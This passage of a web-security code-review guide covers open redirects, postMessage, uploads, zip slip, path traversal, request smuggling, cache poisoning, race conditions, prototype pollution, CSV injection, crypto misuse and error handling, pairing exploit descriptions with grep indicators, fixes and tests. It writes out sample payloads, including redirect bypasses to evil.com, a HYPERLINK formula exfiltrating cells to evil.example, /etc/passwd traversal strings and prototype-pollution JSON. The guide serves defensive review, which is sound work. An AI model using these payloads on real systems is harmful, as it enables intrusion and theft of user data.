**DoubleClickjacking: framing rules do not help.** The attacker's page asks for a double click. The first click closes a small window on top, the second lands on your real page underneath, for example on "Allow". Nothing is framed, so `frame-ancestors`, `X-Frame-Options` and `SameSite` do not apply. **Look for** pages where one click does something sensitive: OAuth consent, payment approval, granting rights, deleting, switching off a protection. **Fix:** keep the button disabled until the page itself has seen a pointer movement or key press, or ask for the password, a passkey or a typed confirmation. **Test:** load the page and click at once without moving the pointer → nothing happens.

## 7. Open redirects (CWE-601)

**Exploit.** `/login?next=https://evil.com` makes phishing look legitimate and chains into OAuth code or token theft (see authn-sessions-tokens.md). Bypasses: `//evil.com`, `/\evil.com`, `https:evil.com`, `%2F%2Fevil.com`, `https://app.example.com@evil.com`, whitespace and control characters.

**Indicators.** `redirect(request.args['next'])`, `res.redirect(req.query.url)`, `return Redirect(returnUrl)`, `header("Location: ".$_GET[...])`, `window.location = params.get('r')`.

**Fix.** Map IDs to fixed destinations, or allow only relative paths: they must start with a single `/`, not `//` or `/\`, and contain no scheme. Parse against the app origin and compare the origin. Use framework helpers (`url_has_allowed_host_and_scheme` in Django, `Url.IsLocalUrl` / `LocalRedirect` in ASP.NET Core).
```python
def safe_next(nxt: str | None) -> str:
    # relative path only; browsers treat a backslash as "/" and strip tab/CR/LF, so reject them outright
    if not nxt or not nxt.startswith("/") or nxt.startswith("//") or any(c in nxt for c in "\\\t\r\n"):
        return "/"
    return nxt
```

## 8. postMessage and client storage

**Exploit.** A `message` listener without an origin check accepts commands or HTML from any window (leading to DOM XSS or actions). `postMessage(secret, '*')` leaks tokens to whatever origin occupies the target window. `localStorage` tokens are stolen by any XSS. PII in `localStorage` persists on shared devices.

**Indicators.** `addEventListener('message'` with no `event.origin` comparison, or with `indexOf`/`includes` checks; `postMessage(.*, ['"]\*['"])`; `localStorage.setItem(` with tokens or PII.

**Fix.** `if (e.origin !== 'https://app.example.com') return;` (exact match), validate the schema of `e.data`, never write it to HTML sinks, and send with an explicit target origin. Keep secrets out of web storage (HttpOnly cookies or a BFF). Steps and tests: playbook §74. The sample was run in Node with a fake window:
```js
const APP = 'https://app.example.com';
const ACTIONS = new Set(['resize', 'open-page']);
window.addEventListener('message', (event) => {
  if (event.origin !== APP || event.source !== frame.contentWindow) return;   // exact origin AND the window you opened
  const { type, height, page } = Object(event.data);
  if (!ACTIONS.has(type)) return;
  if (type === 'resize' && Number.isInteger(height) && height > 0 && height < 5000) frame.style.height = `${height}px`;
  if (type === 'open-page' && Object.hasOwn(PAGES, page)) location.assign(PAGES[page]);   // a name from your own list, never a URL from the message
});
frame.contentWindow.postMessage({ type: 'ready' }, APP);                      // never '*'
```

## 9. SRI and third-party scripts (PCI DSS 6.4.3 / 11.6.1)

**Exploit.** A compromised CDN, analytics or tag-manager script skims payment forms (Magecart). CSP does not stop a compromised script from an allowed origin.

**Fix.** `<script src="https://cdn.example/lib@1.2.3/x.js" integrity="sha384-..." crossorigin="anonymous">` for versioned static assets. SRI doesn't work for dynamically changing URLs, so self-host those or isolate them in an iframe. On payment pages, PCI DSS 4.0.1 **6.4.3** requires an inventory of every script with authorization and integrity assurance plus a written justification, and **11.6.1** requires tamper detection on scripts and security headers (both mandatory since 31 Mar 2025). Code review can check SRI, CSP and the inventory, but it cannot satisfy 11.6.1's runtime detection; report that as a manual or process item. Prefer hosted payment fields or iframes from the PSP. SAQ A scope differs, so verify with the assessor.

**Indicators.** `<script src="https://` without `integrity`; tag managers on checkout pages; `document.createElement('script')` with remote URLs.

## 10. File uploads (CWE-434) and path traversal (CWE-22)

**Upload exploits.** A web shell (`.php`, `.jsp`, `.aspx`) lands in the webroot. SVG/HTML uploads served inline become stored XSS. Polyglots. Content-Type spoofing. Zip-slip on extraction (`../../app/config`). Zip bombs. ImageMagick/Ghostscript/ExifTool parser exploits. Overwrites via user-chosen names. XXE in DOCX/XLSX/SVG.

**Fix.** Allowlist extensions and check magic bytes. Generate random storage names. Store outside the webroot or in object storage. Cap size and count. Serve from a separate sandbox domain with `Content-Disposition: attachment`, `X-Content-Type-Options: nosniff` and a restrictive CSP. Re-encode images. Scan if required. Sandbox the parsers. When extracting archives, validate each entry's resolved path and cap the total uncompressed size and entry count.

**Image, video and document decoders (CWE-434, CWE-409, CWE-78).** The decoder is native code that reads the attacker's bytes: a crafted file runs code or reads files on the server, and a small file that unpacks to a huge or extremely long picture uses up the memory. Check: which formats can reach it (the library's default list is long), limits set **before** decoding, version. Fix: allow only the formats you need (JPEG, PNG, WebP) by magic bytes; limit the pixel total **and** each side (sharp has `limitInputPixels`, which counts only the total; Pillow `MAX_IMAGE_PIXELS`); no SVG, PS, EPS or PDF from users. ImageMagick: a `policy.xml` that denies all coders and then allows those few, denies all delegates, and sets `width`, `height` and `area`. Decode in a separate process without network or credentials. Versions: sharp before 0.35.5 carries a librsvg flaw that can lead to code execution on glibc Linux (GHSA-wq5f-xc86-pv6w); the native library may come from the base image, not the lockfile, so check both. Services that turn an address or HTML into an image (`next/image`, `ImageResponse`, Satori) follow the same rules plus SSRF (access-control-and-apis.md §8). **Test:** an SVG renamed to `.png`, and a picture 1 pixel high and 60,000 wide → 400.

**Decode first, then check, then use exactly that value.** A check on the raw text is worthless when a later step decodes it: `..%2f`, `%252e%252e/`, full-width dots or a double slash pass the filter and become `../` afterwards. For paths: decode once, build the absolute path, check it against the allowed folder, open that same path. For URLs: parse once, check scheme and host of the parsed result, and request that same object, not the original string. Refuse input that still contains an encoded separator after decoding.

**Zip slip exploit.** 1) Build an archive whose entry is named `../../../app/views/index.ejs` (or an absolute path, or a symlink entry pointing at `/etc` followed by a file written "inside" it). 2) Upload it to any import/theme/plugin/backup feature. 3) The extractor writes outside the target directory: overwritten templates or code give RCE, overwritten `authorized_keys`/cron give a shell. `tarfile.extractall()` without a filter, `ZipFile.extractall` in old Pythons, Java `ZipInputStream` + `new File(dest, entry.getName())`, Go `filepath.Join(dest, f.Name)`, Node `adm-zip`/`unzipper` with unchecked names.
```python
import tarfile, zipfile
from pathlib import Path
dest = Path(dest_dir).resolve()
with tarfile.open(path) as tf:
    if any(not (m.isfile() or m.isdir()) for m in tf.getmembers()): raise ValueError("links not accepted")
    tf.extractall(dest, filter="data")        # needed, not enough: Python 3.12+ (backported to 3.8.17+/3.9.17+/3.10.12+/3.11.4+)
with zipfile.ZipFile(path) as zf:
    total = 0
    for info in zf.infolist():
        target = (dest / info.filename).resolve()
        if not target.is_relative_to(dest): raise ValueError("zip slip")
        total += info.file_size
        if total > 500_000_000 or len(zf.infolist()) > 10_000: raise ValueError("too large")   # declared sizes can lie: also cap bytes while streaming
        zf.extract(info, dest)
```
```java
Path target = dest.resolve(entry.getName()).normalize();
if (!target.startsWith(dest)) throw new IOException("zip slip");   // dest = Paths.get(dir).toRealPath()
```
`filter="data"` stops the simple cases (`../`, absolute paths, devices), but Python's own documentation says no filter blocks everything, and crafted links got past it in 2025 and 2026. For archives from outside also refuse every link, extract into a new empty folder, use `extractall` and not `extract`, cap size and count, and keep Python patched.

**Path traversal exploit.** `?file=../../../../etc/passwd`, encoded (`%2e%2e%2f`), double-encoded (`%252e`), `..\` on Windows, absolute paths (`/etc/passwd`, `C:\`), null bytes in older runtimes. Note that `os.path.join(base, "/etc/passwd")` and `path.join`/`Path.resolve` with absolute inputs discard the base.

**Indicators.**
```
rg -n "open\(.*(request|req\.|params|args)|send_file\(|sendFile\(|res\.download\(|readFile(Sync)?\(.*req\.|File\(.*getParameter|Paths\.get\(.*request|os\.path\.join\(.*request|filepath\.Join\(.*r\.(URL|Form)|file_get_contents\([$]_|include\([$]_|zipfile|ZipInputStream|extractall\(" .
```
**Fix.** Canonicalize, then check the prefix:
```python
p = (BASE / name).resolve()
if not p.is_relative_to(BASE.resolve()): abort(400)   # Python 3.9+
```
```js
const BASE = fs.realpathSync('/srv/files');                       // absolute, symlinks resolved
const p = path.resolve(BASE, name);
if (!p.startsWith(BASE + path.sep)) return res.sendStatus(400);   // keep the trailing sep
// path.resolve does not follow symlinks: if users can create links under BASE, also check fs.realpathSync(p)
```
Better still, map IDs to files and never accept paths. Go 1.24+ has `os.Root` for traversal-safe access (verify availability in the target's Go version).

## 11. HTTP request smuggling / desync (CWE-444)

**Exploit.** The front end (CDN, LB, proxy) and the back end disagree on where a request ends. Variants: CL.TE, TE.CL, TE.TE (obfuscated `Transfer-Encoding`), H2→H1 downgrade (H2.CL/H2.TE, CRLF in H2 headers), CL.0 and client-side desync. The attacker prefixes the next user's request to hijack responses, steal cookies, bypass front-end auth, or poison caches. **2025 research** ("HTTP/1.1 Must Die", Kettle, Black Hat USA / DEF CON 33) added **0.CL** and **Expect-header** desyncs (one variant is CVE-2025-32094; verify) and argues that HTTP/1.1 between proxies is inherently unsafe.

**Code and config indicators.** Custom proxies or HTTP parsers. Apps that act on both `Content-Length` and `Transfer-Encoding`. Keep-alive upstream over HTTP/1.1 behind a CDN. Old HAProxy/nginx/Envoy/Node versions (check advisories). Servers that ignore the body on endpoints they think take no body.

**Fix.** Use **HTTP/2 end-to-end** to the origin (no downgrade). If you must downgrade, reject CR/LF in headers, colons in header names and spaces in methods. The front end normalizes ambiguous requests; the back end rejects ambiguity (both CL and TE, duplicate CL, malformed chunking) and closes the connection. Never assume a request has no body. Close connections on server errors. Keep proxy and server versions patched. Mostly infrastructure: report it with a "verify with deployment config" note when only code is available.

**More to check here.**
- **Bodies nobody expects.** Refuse a body on GET, HEAD and OPTIONS at the edge and allow only the methods you use. A handler that answers without reading the body leaves it on the connection, where it is read as the next request: read it or close the connection.
- **AWS ALB:** `drop_invalid_header_fields = true` (default `false`) and `desync_mitigation_mode = "strictest"` (default `defensive`; test old clients first).
- **Chunk parsing.** Parsers that accept a bare line feed or odd chunk extensions disagree with stricter neighbours. Fixed in h11 0.16.0 (CVE-2025-43859), aiohttp 3.10.11 (CVE-2024-52304), Ktor 3.1.1 (CVE-2025-29904), Apache Traffic Server 9.2.10 and 10.0.5 (CVE-2024-53868), and in Go `net/http` (CVE-2025-22871, see the Go release notes). New ones appear every year: compare each HTTP server and proxy with its current advisories.
- **HTTP/2 stream resets (DoS).** Clients open and cancel streams faster than the server stops working on them (CVE-2023-44487), or provoke the server into resetting them (CVE-2025-8671). Fix: patched server, a cap on resets and streams per connection.
- CDN and load-balancer settings that live in a web console are not in the repo: ask for them, and report `likely` until you have seen them.

**Hop-by-hop header trust at gateways.** A client can list any header name in `Connection:` (`Connection: close, X-Forwarded-For`, `Connection: X-Authenticated-User`); a compliant proxy then deletes that header before forwarding. If the back end treats a missing header as "trusted internal caller", or the header carried the identity or client address the gateway added, the client has removed a security control. Back ends must fail closed when an expected gateway header is absent, and gateways should refuse `Connection` values that name headers they rely on. More on gateway and service trust: access-control-and-apis.md §14.

### 11a. Proxy and web-server configuration (nginx, Apache, Envoy, HAProxy; CWE-93, CWE-441, CWE-22)

Read every proxy file in the repo, also templates in Helm charts, Dockerfiles and Terraform. nginx variants (OpenResty, Tengine) behave the same.

**Decoded path sent on (request splitting, high).** nginx decodes the path into `$uri` and `$document_uri`. With `proxy_pass http://app$uri;` an encoded line break in the address becomes a real one in the upstream request: the attacker adds headers or a whole second request that no edge rule has seen. In `return 302 https://example.com$uri;` or `add_header` it adds a response header (§20). Captures (`$1`, named groups) do the same when their pattern allows whitespace, as `.*` does. Fix: `proxy_pass http://app;` without a path, or `$request_uri` (not decoded); captures like `[^\s]+` in place of `.*`; HTTP/2 to the origin (`proxy_http_version 2`, nginx 1.29.4 or later).

**`Upgrade` sent on blindly (h2c smuggling, high).** If the edge passes the client's `Upgrade` header to a back end that speaks HTTP/2 without TLS (h2c), the back end switches protocol and the edge only relays bytes: its path rules, login check and logging no longer apply. The common WebSocket snippet (`proxy_set_header Upgrade $http_upgrade;`) is a finding on a general `location /` or when the back end accepts h2c. Fix: only on the WebSocket route, only for the value `websocket`, and h2c off in the back end:
```nginx
map $http_upgrade $ws_upgrade    { default ""; websocket websocket; }
map $http_upgrade $ws_connection { default ""; websocket upgrade; }
location = /ws { proxy_http_version 1.1; proxy_set_header Upgrade $ws_upgrade; proxy_set_header Connection $ws_connection; proxy_pass http://app; }
```
Apache `SSLEngine optional` (upgrade to TLS inside a plain connection) lets someone on the network shift the answers of an HTTPS session: remove it; Apache 2.4.64 dropped the feature (CVE-2025-49812).

**Open proxy and `CONNECT` (medium).** A proxy that relays to any destination opens the internal network, and over HTTP/2 one connection carries many tunnels. Signs: Apache `ProxyRequests On`, Envoy `allow_connect: true` or a dynamic forward proxy with `domains: ["*"]`, Squid `http_access allow all`. A reverse proxy needs none of them. Fix: off, or a list of allowed hosts **and** ports, a login, private ranges blocked (access-control-and-apis.md §8). Apache's `AllowCONNECT` limits ports only.

**Rule and file do not match (high).**
- nginx `location /static { alias /srv/app/static/; }`: `/static../config.py` leaves the folder by one level. Both end with a slash, or neither does.
- Apache `RewriteRule` that builds a file path from the address (`RewriteRule ^/u/(.*) /data/$1`): encoded characters reach files outside the intended folder or show source code. Apache 2.4.60 fixed a group of these (CVE-2024-38472 to 38477, CVE-2024-39573). Use the newest release, a fixed prefix folder, and a pattern that admits only expected characters.
- A `location`, `<Location>` or `<Files>` rule used as the login check: the application may read the path differently (encoded slash, backslash, `//`, encoded line break, case). The check belongs in the handler (access-control-and-apis.md §14).

**Test** (local copy of the real configuration): `curl --path-as-is` with `/static../`, `/x%0d%0aX-Check:%201`, and `Upgrade: h2c` on a normal page → 400 or 404, no `X-Check` in the back end's log, never `101`; `curl -x http://localhost:PORT http://127.0.0.1/` is refused. `nginx -T` prints the complete nginx configuration with all included files; `apachectl -S` lists the Apache virtual hosts. The nginx example above was not run here: try it with your version.

## 12. Cache poisoning and web cache deception

**Deception exploit.** The victim is lured to `/account/profile/x.css` (or `/account;x.css` in Spring, `%23`, `%3f`, `..%2f` normalization). The cache keys on the static extension and stores the victim's private page, and the attacker then fetches it. **Poisoning exploit:** an unkeyed input (`X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Original-URL`, query params excluded from the key, a fat GET body) changes the response, and the poisoned version is cached for everyone (XSS, redirects, DoS).

**Fix.** Send `Cache-Control: no-store, private` on every dynamic or authenticated response. Make sure CDN rules don't override origin headers. Enable the Content-Type vs extension check where the CDN offers it. Keep path parsing consistent between cache and origin. Don't reflect unkeyed headers. Strict routing: no wildcard path suffixes on sensitive routes. Indicators: catch-all routes (`/account/**`), `X-Forwarded-Host` used in URLs, missing cache headers on authenticated responses.

**APIs.** JSON APIs are cached too: a CDN rule such as "cache `/api/*` for 60 s", a framework cache decorator on a handler whose output depends on the caller, or a shared cache that ignores the `Authorization` header in its key will serve one user's response to the next. For every row in the API inventory table (access-control-and-apis.md §1a) that needs authentication, the response must carry `Cache-Control: no-store` (or `private`), and any server-side cache key must include the user or tenant. Proof: request the same URL as user A and then as user B through the cache; B never gets A's body. Fix: playbook §59, recipe 20.

**Caches inside the framework (high).** `'use cache'`, `unstable_cache`, `cachedEventHandler`, route rules such as `swr` and `isr`, and home-made memo or Redis caches store the **result of a function**. If that function, or one it calls, reads a cookie, header, session, tenant, locale or preview flag that is not part of the key, the next visitor gets the previous visitor's data. For each hit list what the function reads and compare it with the key. Fix: put every input into the key; personal data only in a per-request or per-user cache; error answers and preview content are never stored. Frameworks have had this bug themselves: Next.js fixed several in September and November 2026, and Nuxt from 4.4.0 could store one user's `_payload.json` for others (fixed in 4.5.1; **also empty the CDN cache**, the update does not remove stored copies). Versions: lang-javascript-typescript.md. **Test:** the same page as A, as B and without login, and once with preview on and then off → nothing of the earlier visitor.

## 13. Host header attacks

**Exploit.** Password-reset link poisoning, cache poisoning, routing to internal vhosts, and SSRF-like access via absolute-URI requests. **Indicators.** `req.headers.host`, `request.get_host()`, `$_SERVER['HTTP_HOST']`, `X-Forwarded-Host`, `X-Forwarded-Proto` or `X-Forwarded-Port` used to build URLs (an empty or odd value counts as invalid, not as "not set"); `ALLOWED_HOSTS = ['*']`; framework `trust proxy` set to `true` for all hops. **Fix:** a configured canonical base URL, a Host allowlist (Django `ALLOWED_HOSTS`, ASP.NET `AllowedHosts`), and trusting forwarded headers only from known proxy IPs.

## 14. Business logic and race conditions (CWE-362/367/841)

**Exploit.** Limit-overrun races: a coupon redeemed 20 times, a double withdrawal, or gift-card balance reused, by firing parallel requests. HTTP/2 **single-packet attacks** make the timing reliable. TOCTOU: check the balance, then deduct in a separate statement. Client-sent price, quantity, discount or role values. Negative quantities. Skipped workflow steps. Integer overflow in totals. Replayed payment callbacks.

**Indicators.** Read-modify-write without a transaction or lock (`x = get(); if x.bal >= amt: x.bal -= amt; save(x)`). `price`/`total`/`discount` read from the request body. Missing unique constraints on redemption tables. Webhooks processed without dedup.

**Fix.**
```sql
-- atomic conditional update; check rows affected == 1
UPDATE accounts SET balance = balance - :amt WHERE id = :id AND balance >= :amt;
-- one-time use enforced by the DB
CREATE UNIQUE INDEX one_redemption ON redemptions(coupon_id, user_id);
```
Also: `SELECT ... FOR UPDATE` inside a transaction, or the right isolation level with serialization-failure retries. Use **idempotency keys** for payment and order APIs: store the key + request hash + response under a unique constraint, return the stored response on retry, and reject the same key with a different body. Recompute prices server-side. Validate state transitions with an explicit state machine. Validate quantity ranges. Test with parallel requests (Burp/Turbo Intruder single-packet, or a test harness using `asyncio.gather` / `Promise.all`).

**An outside service in the middle (reserve, call, settle).** Playbook §32 explains the steps. The sample was run with SQLite and a fake provider (`FOR UPDATE` left out there; keep it for PostgreSQL and MySQL). `db`, `provider` and `Refused` are yours; a unique constraint on `request_key` stops two parallel requests with one key.
```python
def refund(db, provider, payment_id, amount, request_key):
    with db.transaction():                       # 1. reserve: lock the payment, count every refund that has not failed
        row = db.one("SELECT payment_id, amount, state FROM refunds WHERE request_key = ?", request_key)
        if row is None:
            paid = db.one("SELECT amount FROM payments WHERE id = ? FOR UPDATE", payment_id)["amount"]
            used = db.one("SELECT COALESCE(SUM(amount), 0) AS n FROM refunds WHERE payment_id = ? AND state <> 'failed'", payment_id)["n"]
            if amount <= 0 or used + amount > paid:
                raise Refused("more than what is left")
            row = db.insert("refunds", payment_id=payment_id, amount=amount, request_key=request_key, state="pending")
        elif (row["payment_id"], row["amount"]) != (payment_id, amount):
            raise Refused("this key was used for another refund")
    if row["state"] != "pending":
        return row["state"]
    try:                                         # 2. call, outside any transaction, with the stored key
        provider.refund(payment_id, amount, idempotency_key=request_key)
        state = "done"
    except provider.Declined:                    # a clear "no" is the only thing that frees the amount
        state = "failed"
    except provider.Unknown:                     # timeout, broken connection, 5xx: it may have happened
        return "pending"                         # a job repeats step 2 with the same key
    with db.transaction():                       # 3. settle: only a pending row moves
        db.run("UPDATE refunds SET state = ? WHERE request_key = ? AND state = 'pending'", state, request_key)
    return state
```

**Races between different steps.** Not only "the same request twice". 1) An item is added to the basket while the payment for the old total is being confirmed. 2) The address is changed while the confirmation mail is being prepared: the code reads the address once and the token a second time, and B's token goes to A. 3) A record exists for a moment with an empty token, secret or role, and a request with an empty value matches it. 4) The session is marked as logged in one line before the "second factor missing" mark. Fix: freeze or version the order when payment starts and compare the version when it is confirmed; read all values that belong together in **one** query; insert complete rows in one transaction; refuse empty and `null` tokens before the lookup; set session fields together. **Test:** change the basket between "pay" and "confirm" → refused; look up a token with `""` and `null` → no match.

**Rounding.** Many tiny conversions or partial refunds that each round in the customer's favour add up. Fix: whole minor units or a decimal type (never `float`), one rounding rule that goes against the requester, a minimum amount, and the last part takes the remainder, so that the parts always equal the whole. Some currencies have no or three decimals: do not multiply by 100 everywhere. **Test:** split 10.00 into three parts → the sum is 10.00; 1,000 conversions of the smallest amount give no gain.

## 14a. Prototype pollution and parameter pollution (CWE-1321, CWE-235)

**Prototype pollution exploit (Node).** 1) Send `{"__proto__": {"isAdmin": true}}` or `{"constructor": {"prototype": {"isAdmin": true}}}` in JSON, or `?__proto__[isAdmin]=true` in a query string. 2) Middleware or a handler deep-merges it into an object (`_.merge`, `_.defaultsDeep`, `$.extend(true, ...)`, `deepmerge`, hand-rolled `merge(target, src)` loops, `set(obj, req.body.path, value)`). 3) `Object.prototype.isAdmin` is now `true` for **every** object in the process, so `if (user.isAdmin)` passes for everyone; other gadgets give RCE (polluted `shell`/`env`/`NODE_OPTIONS` reaching `child_process`, template-engine options such as EJS `outputFunctionName`/`escapeFunction`) or DoS. Client-side variants pollute from `location.hash`/query parsers into DOM-XSS gadgets.

**Indicators.**
```
rg -n "_\.(merge|mergeWith|defaultsDeep|set|setWith|zipObjectDeep)\(|[$]\.extend\( *true|deepmerge|merge-deep|deep-extend|dot-prop|set-value|Object\.assign\(\w+, *req\.|for *\(const +\w+ +in +(src|source|req\.)" .
```
**Fix.** Never deep-merge request data into existing objects; validate the body against a schema (zod/ajv with `additionalProperties: false`) and copy allowlisted fields. In merge/set helpers, skip `__proto__`, `constructor`, `prototype` keys. Use `Object.create(null)` or `Map` for user-keyed dictionaries. Keep lodash and friends patched. As defence in depth: `node --disable-proto=delete` and `Object.freeze(Object.prototype)` at startup (test for breakage).

**HTTP parameter pollution exploit.** `?amount=10&amount=1000` or `role=user&role=admin`: the WAF or validator reads the first value, the app reads the last, or Express/`qs` turns duplicates into an array (`["user","admin"]`) that slips past `=== 'admin'`/string checks and later coerces. Also `?user[id]=5` becoming an object (`qs` nesting), JSON bodies with duplicate keys parsed differently by gateway and service, and server-side requests built by string concatenation (`"/api?acct=" + input` with input `1&admin=true`). **Fix:** validate types strictly (reject arrays/objects where a scalar is expected), set the parser to simple mode where nesting isn't needed (`app.set('query parser', 'simple')`, verify for your Express version), build outbound query strings with `URLSearchParams`/`urlencode`, and make every layer use the same parser.

## 14b. CSV / formula injection (CWE-1236)

**Exploit.** 1) The attacker sets their name or a ticket title to `=HYPERLINK("https://evil.example/?d="&A2&B2,"Click")` or a `=cmd|' /C calc'!A0`-style DDE payload. 2) An admin exports users or tickets to CSV/XLSX and opens it in Excel/LibreOffice/Sheets. 3) The formula exfiltrates neighbouring cells when clicked, or (on old/misconfigured clients) runs commands after warnings.

**Indicators.** CSV/XLSX export code (`csv.writer`, `fputcsv`, `json2csv`, `papaparse.unparse`, `CSVPrinter`, `exceljs`, `openpyxl`) writing user-controlled fields without escaping.

**Fix.** For every cell from user data that begins with `=`, `+`, `-`, `@`, tab (`0x09`) or carriage return (`0x0D`), prefix a single quote `'` (and quote the field; escape embedded quotes per RFC 4180). Apply it after any trimming. For XLSX libraries, write values as strings, not formulas. Document that numeric negatives may need a typed column instead of escaping.

## 15. Cryptographic misuse (A04:2025)

| Indicator | Why it's broken | Fix |
|---|---|---|
| `AES/ECB`, `MODE_ECB`, `Cipher.getInstance("AES")` (Java defaults to ECB) | Reveals patterns, no integrity | AES-256-GCM or ChaCha20-Poly1305; or libsodium/Tink |
| Static, zero or counter-reused IV/nonce (`iv = b'\x00'*16`, `nonce = "123..."`) | Nonce reuse in GCM is catastrophic (key-stream and auth-key recovery) | Random 96-bit nonce per message (or a misuse-resistant AEAD such as AES-GCM-SIV) |
| CBC without MAC; MAC-then-encrypt | Padding oracles | AEAD |
| `Math.random()`, `random.random()`, `rand()`, `new Random()`, `uuid1` for tokens or keys | Predictable | `crypto.randomBytes`/`crypto.randomUUID`, Python `secrets`, `SecureRandom`, `random_bytes` |
| MD5/SHA-1 for passwords or signatures | Collisions, fast cracking | See authn-sessions-tokens.md; SHA-256+ for integrity, HMAC for auth |
| `==` on MACs or tokens | Timing oracle | `hmac.compare_digest`, `crypto.timingSafeEqual`, `MessageDigest.isEqual`, `hash_equals` |
| Hardcoded keys, keys in repo or env files committed | Key compromise | KMS or secret manager; rotation |
| `verify=False`, `rejectUnauthorized: false`, `InsecureSkipVerify: true`, `TrustAllCerts`, `CURLOPT_SSL_VERIFYPEER => false` | MITM | Keep verification on; pin a CA bundle if needed |
| TLS 1.0/1.1, `SSLv3`, RC4/3DES/CBC-SHA1 suites | Weak transport | TLS 1.2+ (prefer 1.3), AEAD-only suites; Mozilla "intermediate" profile (verify current values at ssl-config.mozilla.org) |
| RSA PKCS#1 v1.5 encryption, RSA < 2048 | Oracles, weak keys | RSA-OAEP ≥2048 or X25519/ECDH; Ed25519/ECDSA P-256 for signatures |
| Homemade crypto or "encryption" via XOR/base64 | Not crypto | A vetted library |

```
rg -n "ECB|Cipher\.getInstance\(\"AES\"\)|iv *= *(b?['\"]|bytes\(16\)|new byte\[16\])|Math\.random\(|random\.(random|randint)\(|new Random\(|verify *= *False|rejectUnauthorized: *false|InsecureSkipVerify: *true|TLSv1(\.1)?['\"]|SSLv3|createCipher\(" .
```

**Signatures: small print.**
- **A signature is not an ID.** Several valid encodings of one signature can exist, so "have I seen this signature?" lets a changed copy through. Remember the message ID or nonce.
- **Verifiers with gaps.** Hand-written or pure-JavaScript checks miss range and padding tests, and then accept forged values. node-forge needs 1.4.3 or later (CVE-2026-33894, CVE-2026-33895, CVE-2026-125335). Java 17.0.2 and 18 before the April 2022 update accept an ECDSA signature made of zeros (CVE-2022-21449): check the runtime in the base image. Use the platform's crypto. **Test:** an all-zero and a one-bit-changed signature → refused.
- **One ciphertext, two keys (key commitment).** AES-GCM and ChaCha20-Poly1305 do not prove **which** key was used. It matters when the code tries several keys, derives the key from a password, or stores the data key apart from the data. Fix: choose the key by a stored key ID, and store and check a key commitment, or use a library that does. The older Amazon S3 encryption clients are affected (AWS-2025-032: upgrade to the newest major version).

**Post-quantum change: report as information, not as a vulnerability.** Traffic and files recorded today can be decrypted once large quantum computers exist, so RSA and elliptic-curve **encryption** of data that must stay secret for many years needs a plan (NIST IR 8547, October 2026; look up its current dates). Check: is there a list of where public-key crypto is used, is an algorithm name stored with each encrypted or signed record, and do columns fit larger keys and signatures? Recommend hybrid key exchange (X25519 with ML-KEM-768) for long-lived secrets. Never hand-written ML-KEM or ML-DSA: even libraries had faulty comparisons (wolfSSL CVE-2026-10097; Rust `ml-dsa` before 0.1.0-rc.4, CVE-2026-24850). Use a current library and tests with invalid inputs.

## 16. Error handling and logging (A10:2025 + A09:2025)

**A10 exploits.** **Fail-open:** an exception in an auth, permission, signature or license check falls into `catch` that returns allow or continues. A DB error mid-transfer with no rollback enables double-spend. Resources aren't released after an exception (DoS). Verbose errors (stack traces, SQL errors, file paths, framework versions) help SQLi and recon. Unchecked return values (`verify()` result ignored). Null dereference crashes.

**Indicators.**
```
rg -n "except *(Exception)?:\s*(pass|continue|return True)|except.*:\s*$|catch *\([^)]*\) *\{\s*\}|catch *\{\s*\}|catch.*\{\s*return (true|next\(\))|on_error.*allow|rescue *=> *e\s*$|rescue nil|_ = .*Verify|err *!= *nil *\{\s*\}|\.printStackTrace\(\)|DEBUG *= *True|app\.debug *= *True|stack: *err\.stack|res\.(send|json)\(err\)|includeStacktrace|customErrors mode=\"Off\"|display_errors *= *On" .
```
**Fix.**
- **Fail closed:** wrap security decisions so that any exception denies. Roll back whole transactions on error. Check every return value of verification functions.
  ```python
  # VULNERABLE
  try: allowed = policy.check(user, obj)
  except Exception: allowed = True
  # FIXED
  try: allowed = policy.check(user, obj)
  except Exception: log.exception("authz error", extra={"cid": cid}); allowed = False
  ```
- One global exception handler returns a generic message plus a correlation ID. No stack traces, SQL or internal paths in responses. Debug off in production.
- Rate-limit and aggregate repeated errors; monitor error spikes.

**An error read as "no" can open the setup page (high).** `isInstalled()`, `hasAdmin()`, `isLocked()` or `isConfigured()` asks the database, the database is overloaded, and `catch` returns `false`. The attacker causes that error with many connections; the application believes it is new, shows the installer on a live site and lets them create the first admin. Fix: three answers (yes, no, **unknown**), and unknown means 503. Setup also needs a secret given at deployment, and is switched off or removed once it is done. **Test:** stop the database and open the setup address → 503, not the form.

**Logging (A09).**
- Log (who, what, when, where, outcome): authentication success and failure, MFA events, access-control denials, input-validation failures, admin actions, privilege changes, deserialization and signature failures, rate-limit triggers.
- **Never log** passwords, OTPs, session IDs, tokens (JWT, OAuth, API keys), full PANs, secrets, connection strings, or full prompt/response bodies with PII. Watch request-dumping middleware (`morgan('combined')` with auth headers, `logging.debug(request.headers)`, `log.info(req.body)`).
- **Log injection (CWE-117):** neutralize CR/LF (and ANSI escapes) in user-controlled fields, or use structured JSON logging that encodes them. Parameterized logging alone does not stop forged lines in plain-text logs. Beware lookup-style injection in logging frameworks (Log4Shell lineage) and keep them patched.
- Protect log integrity and access, and ship logs off-host.
```
rg -n -i '\b(console|logger|log)\.(log|info|debug|warn|error)\(.*(password|passwd|secret|token|authorization|cookie|card|ssn|api_?key)' .
rg -n 'console\.log\(req\.(body|headers)|logger\.\w+\(.*request\.(headers|body|data)|morgan\(.combined' .
```

## 17. Files and pages the web server should not serve (CWE-548, CWE-530, CWE-538, CWE-540)

**Exploit.** Testers ask for a folder instead of a page, and for names people leave behind. 1) `/uploads/` answers with a list of every file (directory listing). 2) `/index.php.bak`, `/config.old`, `/backup.zip`, `/db.sql`, `/.env` or `/.git/config` is returned as plain text: source code, passwords, customer data. 3) `main.js.map` gives back the readable front-end source with comments. 4) `/phpinfo.php`, sample apps, test pages and installer pages from the framework or server package are still there. 5) `robots.txt`, `sitemap.xml` and HTML comments name the admin area, the staging host or an internal ticket. 6) A search engine has indexed pages that were "only linked internally".

**Indicators.** The listing and file greps in "Grep first". Then read two things greps cannot judge: which folder is the **web root** (nginx `root`, Apache `DocumentRoot`, Express `express.static(...)`, Go `http.FileServer`, the target of the `COPY` line in the Dockerfile) and what ends up in it. Serving the project folder itself (`express.static(".")`, `COPY . /usr/share/nginx/html`) publishes `.git`, configuration and backups. Go's `http.FileServer(http.Dir(...))` lists folders by default; nginx and Express static do not.

**Fix.**
- Publish a **build output folder** that contains only what visitors need, never the project folder. Keep backups, dumps and exports out of it.
